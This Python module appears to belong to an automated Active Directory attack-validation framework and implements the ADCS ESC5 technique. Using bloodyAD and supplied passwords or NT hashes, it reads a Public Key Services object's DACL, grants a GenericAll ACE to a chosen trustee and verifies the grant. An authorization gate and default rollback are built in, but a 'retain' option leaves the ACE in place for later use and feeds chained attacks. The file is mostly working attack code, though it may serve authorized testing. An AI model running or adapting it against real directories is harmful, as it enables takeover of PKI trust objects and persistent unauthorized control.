"""ADCS-ESC5: prove and restore control of a PKI Configuration object ACL.

This covers objects in the selected forest's Public Key Services branch,
including NTAuthCertificates, AIA, and Enrollment Services. It does not cover
the CA server or RPC/DCOM paths. It grants a previously absent GenericAll ACE, reads
the PKI object's DACL independently, then removes that exact ACE and confirms
its absence. A writable PKI object can feed later trust changes; this executor
proves that control primitive without changing the NTAuth trust certificate set.
"""
from __future__ import annotations

import re
from typing import Any

from .. import proof, states
from ..recommend import ParamSpec, values
from .base import (ValidationExecutor, StepRecord, redact_argv, Capability,
                   CAP_CONTROL, ControlGrant)


_ACE = re.compile(r"^nTSecurityDescriptor\.ACL\.(\d+)\.(Trustee|Right):\s*(.*)$", re.I | re.M)


def _pki_dn(value: str) -> bool:
    if not isinstance(value, str):
        return False
    lower = value.strip().casefold()
    branch = "cn=public key services,cn=services,cn=configuration,"
    if lower.startswith(branch):
        root = lower[len(branch):]
    elif "," + branch in lower and lower.startswith("cn="):
        root = lower.rsplit("," + branch, 1)[1]
    else:
        return False
    return bool(re.fullmatch(r"dc=[^,=]+(?:,dc=[^,=]+)*", root))


def _acl(text: str) -> dict[int, dict[str, str]]:
    entries: dict[int, dict[str, str]] = {}
    for number, field, value in _ACE.findall(text):
        entries.setdefault(int(number), {})[field.lower()] = value.strip()
    return entries


def _has_right(entries: dict[int, dict[str, str]], trustee: str,
               rights: tuple[str, ...]) -> bool:
    wanted = trustee.rsplit("\\", 1)[-1].casefold()
    for entry in entries.values():
        names = [x.strip().rsplit("\\", 1)[-1].casefold()
                 for x in entry.get("trustee", "").split(";")]
        granted = entry.get("right", "").upper().split("|")
        if wanted in names and any(right in granted for right in rights):
            return True
    return False


class ADCSESC5Executor(ValidationExecutor):
    technique = "ADCS-ESC5"
    technique_class = "adcs"
    terminal_kind = "file_write_readback"
    mutating = True
    retention_supported = True
    verified_recipe = True  # an authorized lab NTAuth ACL fixture; stock low-priv has no control
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_ACL_CONTROL})
    recipe_ref = ("Lab-fixture-verified ESC5 PKI-object ACL control: read selected PKI object DACL; "
                  "add GenericAll ACE via bloodyAD; read back; restore by default or retain explicitly")

    def can_refresh_identity(self, ctx) -> bool:
        cfg = ctx.config
        return bool(cfg.retain_access and not cfg.use_kerberos_cache
                    and (cfg.password is not None or cfg.nt_hash))

    @staticmethod
    def _current_trustee(trustee, cfg) -> bool:
        domain = (cfg.domain or "").casefold()
        name = (trustee or "").strip()
        if "\\" in name:
            realm, name = name.split("\\", 1)
            if realm.casefold() not in (domain, domain.split(".", 1)[0]):
                return False
        elif "@" in name:
            name, realm = name.rsplit("@", 1)
            if realm.casefold() != domain:
                return False
        active = (cfg.username or "").rsplit("\\", 1)[-1].split("@", 1)[0]
        return bool(name and name.casefold() == active.casefold())

    def rescan_after_retained(self, ctx, receipt) -> bool:
        mutation = receipt.get("mutation") or {}
        terminal = receipt.get("terminal_fact") or {}
        return bool(self.can_refresh_identity(ctx)
                    and receipt.get("complete") is True
                    and mutation.get("retained") is True
                    and terminal.get("ok") is True
                    and self._current_trustee(terminal.get("trustee"), ctx.config))

    def param_specs(self, ctx, finding):
        root = ",".join("DC=" + part for part in ctx.config.domain.split("."))
        dn = (finding.entity or {}).get("pki_object_dn") or (
            "CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration," + root)
        return [
            ParamSpec("pki_object_dn", "free", "PKI object DN under Public Key Services in the forest Configuration partition.",
                      dn, "ESC5 applies to writable PKI trust objects.",
                      validator=lambda value: None if _pki_dn(value)
                      else "must name a Public Key Services object in a Configuration partition"),
            ParamSpec("trustee", "free", "Principal receiving a temporary GenericAll ACE.",
                      (finding.entity or {}).get("trustee") or ctx.config.username or "",
                      "The new grant must be absent in the baseline DACL."),
        ]

    def target_identity(self, ctx, finding, params) -> dict[str, Any]:
        return ctx.config.resolve_target_identity(values(params)["pki_object_dn"])

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"bloodyAD get object --attr nTSecurityDescriptor --resolve-sd '{v['pki_object_dn']}'",
            f"bloodyAD add genericAll '{v['pki_object_dn']}' '{v['trustee']}'",
            "independent DACL read-back requires the new GenericAll ACE",
            ("RETAIN: leave the proved ACE in place for later use"
             if ctx.config.retain_access else
             "ROLLBACK: remove that ACE and read back its absence"),
        ]

    @staticmethod
    def _auth(cfg) -> list[str]:
        if not cfg.username or (cfg.password is None and not cfg.nt_hash):
            return []
        return ["bloodyAD", "-d", cfg.domain, "-u", cfg.username,
                "-p", cfg.nt_hash or cfg.password, "-H", cfg.dc_ip, "-i", cfg.dc_ip]

    def _read(self, ctx, target, steps, name):
        argv = self._auth(ctx.config) + ["get", "object", "--attr", "nTSecurityDescriptor",
                                          "--resolve-sd", target]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        out = (res.stdout or "") + (res.stderr or "")
        ok = (res.returncode == 0 and
              f"distinguishedName: {target}".casefold() in out.casefold() and
              "nTSecurityDescriptor.ACL." in out)
        steps.append(StepRecord(name, ok, redact_argv(argv), res.returncode))
        return ok, _acl(out) if ok else {}

    def _change(self, ctx, action, target, trustee, steps, name):
        argv = self._auth(ctx.config) + [action, "genericAll", target, trustee]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        ok = res.returncode == 0 and not res.error and not res.timed_out
        steps.append(StepRecord(name, ok, redact_argv(argv), res.returncode))
        return ok

    def execute(self, ctx, finding, params):
        v = values(params)
        target, trustee = v["pki_object_dn"], v["trustee"]
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "verified": False, "method": None}}

        def finish(terminal=None, complete=False):
            return self._artifact(steps, gate, mutation, terminal, complete, errors)

        if ctx.config.retain_access and ctx.composed:
            errors.append("retention_unsupported_in_composed_chain")
            return finish()
        if not self._auth(ctx.config):
            errors.append("operator_credentials_unavailable")
            return finish()
        read_ok, acl = self._read(ctx, target, steps, "baseline_pki_dacl")
        if not read_ok:
            errors.append("pki_dacl_unreadable")
            return finish()
        if not _has_right(acl, ctx.config.username,
                          ("WRITE_DACL", "GENERIC_ALL")):
            errors.append("pki_dacl_control_unconfirmed")
            return finish()
        if _has_right(acl, trustee, ("GENERIC_ALL",)):
            errors.append("new_ace_already_present")
            return finish()
        verdict = ctx.authorizer.authorize("pki_acl_write",
                                           {"target": target, "trustee": trustee})
        if verdict == "denied":
            gate.update(classifier="denied", op="pki_acl_write")
            errors.append("gate_denied:pki_acl_write")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="pki_acl_write")

        ctx._pending_teardown = {"target": target, "trustee": trustee}
        wrote = self._change(ctx, "add", target, trustee, steps, "grant_pki_control")
        read_ok, after = self._read(ctx, target, steps, "pki_dacl_readback")
        granted = read_ok and _has_right(after, trustee, ("GENERIC_ALL",))
        if not wrote or not granted:
            errors.append("pki_acl_grant_unconfirmed")
            if read_ok and not granted:
                ctx._pending_teardown = None
            else:
                mutation["applied"] = True
            return finish()
        mutation["applied"] = True
        terminal = proof.build_terminal_fact(
            self.terminal_kind, ok=True,
            predicate=(f"wrote and independently read back a new GenericAll ACE for "
                       f"{trustee} on the selected PKI object"),
            proof_token=proof.proof_token(self.technique, ctx.config.domain,
                                          target, trustee, "pki_acl_confirmed"),
            extra={"target": target, "trustee": trustee, "rights": "GenericAll"})
        if ctx.config.retain_access:
            mutation["retained"] = True
            return finish(terminal, True)
        if ctx.composed:
            artifact = finish(terminal, True)
            artifact["teardown_obligation"] = {"target": target, "trustee": trustee}
            return artifact
        mutation["rollback"] = self.teardown(ctx, {"target": target, "trustee": trustee}, steps)
        if not mutation["rollback"]["verified"]:
            errors.append("rollback_unverified")
        return finish(terminal, bool(mutation["rollback"]["verified"]))

    def teardown(self, ctx, obligation, steps=None):
        steps = steps if steps is not None else []
        target, trustee = obligation["target"], obligation["trustee"]
        if ctx.authorizer.authorize("rollback", {"target": target, "trustee": trustee}) == "denied":
            return {"performed": False, "verified": False, "method": None}
        removed = self._change(ctx, "remove", target, trustee, steps, "remove_pki_control")
        read_ok, acl = self._read(ctx, target, steps, "pki_dacl_restore_readback")
        return {"performed": True,
                "verified": bool(removed and read_ok and not _has_right(acl, trustee, ("GENERIC_ALL",))),
                "method": "remove GenericAll ACE and read back its absence"}

    def chain_eff(self, ctx, finding):
        return frozenset({states.control_for(self._params(ctx, finding)["pki_object_dn"].value)})

    def produced(self, ctx, finding, params, artifact):
        if not artifact.get("complete"):
            return []
        retained = (artifact.get("mutation") or {}).get("retained") is True
        if not retained and not (ctx.composed and artifact.get("teardown_obligation")):
            return []
        target, trustee = values(params)["pki_object_dn"], values(params)["trustee"]
        return [Capability(state=states.control_for(target), channel=CAP_CONTROL,
                           value=ControlGrant(trustee, target, "GenericAll"), principal=trustee)]

    @staticmethod
    def _artifact(steps, gate, mutation, terminal, complete, errors):
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal,
                "complete": complete, "errors": errors}
